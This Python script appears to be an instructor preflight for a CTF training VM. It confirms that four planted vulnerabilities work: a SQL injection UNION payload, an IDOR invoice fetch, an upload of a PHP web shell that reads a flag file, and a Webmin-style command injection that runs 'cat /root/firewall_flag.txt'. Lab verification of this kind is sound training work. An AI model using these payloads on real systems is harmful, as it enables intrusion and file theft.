#!/usr/bin/env python3
"""Instructor preflight that proves all four native VM routes are present."""

from __future__ import annotations

import argparse
import http.client
import ipaddress
import socket
import ssl
import subprocess
import sys
import time
import urllib.parse
import urllib.request
from pathlib import Path


def load_env(path: Path) -> dict[str, str]:
    values: dict[str, str] = {}
    for raw_line in path.read_text(encoding="utf-8").splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        key, value = line.split("=", 1)
        values[key] = value.strip().strip('"').strip("'")
    return values


def fetch(url: str, *, data: bytes | None = None, headers: dict[str, str] | None = None) -> bytes:
    request = urllib.request.Request(url, data=data, headers=headers or {})
    context = ssl._create_unverified_context() if url.startswith("https://") else None
    with urllib.request.urlopen(request, timeout=5, context=context) as response:
        return response.read()


def wait_for(check, label: str, timeout: int = 90) -> None:
    deadline = time.monotonic() + timeout
    last_error: Exception | None = None
    while time.monotonic() < deadline:
        try:
            check()
            return
        except Exception as exc:  # noqa: BLE001 - aggregate startup failures
            last_error = exc
            time.sleep(2)
    raise RuntimeError(f"{label} did not become ready: {last_error}")


def check_port(host: str, port: int) -> None:
    with socket.create_connection((host, port), timeout=3):
        return


def upload_php(host: str) -> bytes:
    boundary = "----LimitedCTFVerifierBoundary"
    payload = b'<?php echo file_get_contents("/var/lib/limited-ctf/upload_flag.txt"); ?>'
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="document"; filename="route-check.php"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + payload + f"\r\n--{boundary}--\r\n".encode()
    connection = http.client.HTTPConnection(host, 8080, timeout=6)
    connection.request(
        "POST",
        "/",
        body=body,
        headers={
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Content-Length": str(len(body)),
        },
    )
    response = connection.getresponse()
    response.read()
    connection.close()
    if response.status not in (200, 302):
        raise RuntimeError(f"upload returned HTTP {response.status}")
    return fetch(f"http://{host}:8080/uploads/route-check.php")


def require_contains(actual: bytes | str, expected: bytes | str, message: str) -> None:
    if expected not in actual:
        raise RuntimeError(message)


def require_inactive_external_postgres(host: str) -> None:
    if ipaddress.ip_address(host).is_loopback:
        return
    try:
        check_port(host, 5432)
    except OSError:
        return
    raise RuntimeError("PostgreSQL is reachable on the training interface")


def require_services_active() -> None:
    completed = subprocess.run(
        [
            "systemctl",
            "is-active",
            "limited-ctf-portal",
            "limited-ctf-firewall",
            "apache2",
            "ssh",
            "postgresql",
        ],
        text=True,
        capture_output=True,
        check=False,
    )
    if completed.returncode != 0:
        raise RuntimeError(completed.stdout.strip() + " " + completed.stderr.strip())


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--lab-config", type=Path, required=True)
    parser.add_argument("--round-env", type=Path, required=True)
    args = parser.parse_args()

    config = load_env(args.lab_config)
    env = load_env(args.round_env)
    host = config["LAB_BIND_IP"]
    results: list[tuple[str, bool, str]] = []

    def record(name: str, operation) -> None:
        try:
            operation()
            results.append((name, True, "present"))
        except Exception as exc:  # noqa: BLE001 - report every route
            results.append((name, False, str(exc)))

    wait_for(lambda: fetch(f"http://{host}:8000/health"), "portal")
    wait_for(lambda: fetch(f"http://{host}:8080/"), "upload service")
    wait_for(lambda: fetch(f"https://{host}:10000/"), "legacy firewall console")
    wait_for(lambda: check_port(host, 22), "SSH target")

    record(
        "native system services",
        require_services_active,
    )

    injection = "x%' UNION SELECT 'CHECK','route-ok','0'-- "
    search_url = f"http://{host}:8000/api/products?{urllib.parse.urlencode({'search': injection})}"
    record(
        "1 SQL injection",
        lambda: require_contains(fetch(search_url), b"route-ok", "benign UNION marker was not returned"),
    )

    record(
        "2 IDOR",
        lambda: require_contains(
            fetch(f"http://{host}:8000/invoice/1002", headers={"Cookie": "lab_user=student"}),
            env["FLAG_IDOR"].encode(),
            "cross-account invoice was not exposed",
        ),
    )

    record(
        "3 unrestricted executable upload",
        lambda: require_contains(
            upload_php(host),
            env["FLAG_UPLOAD"].encode(),
            "uploaded PHP did not execute",
        ),
    )

    webmin_data = urllib.parse.urlencode(
        {"expired": "", "new1": "route-check", "new2": "route-check", "old": "cat /root/firewall_flag.txt"}
    ).encode()
    record(
        "4 legacy firewall CVE emulation",
        lambda: require_contains(
            fetch(
                f"https://{host}:10000/password_change.cgi",
                data=webmin_data,
                headers={"Content-Type": "application/x-www-form-urlencoded", "Referer": f"https://{host}:10000/"},
            ),
            env["FLAG_FIREWALL"].encode(),
            "command output was not returned",
        ),
    )

    record("PostgreSQL not exposed", lambda: require_inactive_external_postgres(host))

    print("\nLimited CTF native VM preflight")
    print("=" * 36)
    for name, passed, detail in results:
        print(f"[{'PASS' if passed else 'FAIL'}] {name}: {detail}")

    failures = [name for name, passed, _ in results if not passed]
    if failures:
        print(f"\nPreflight failed for {len(failures)} check(s).", file=sys.stderr)
        return 1
    print("\nAll four intended routes are reproducible on native VM services.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
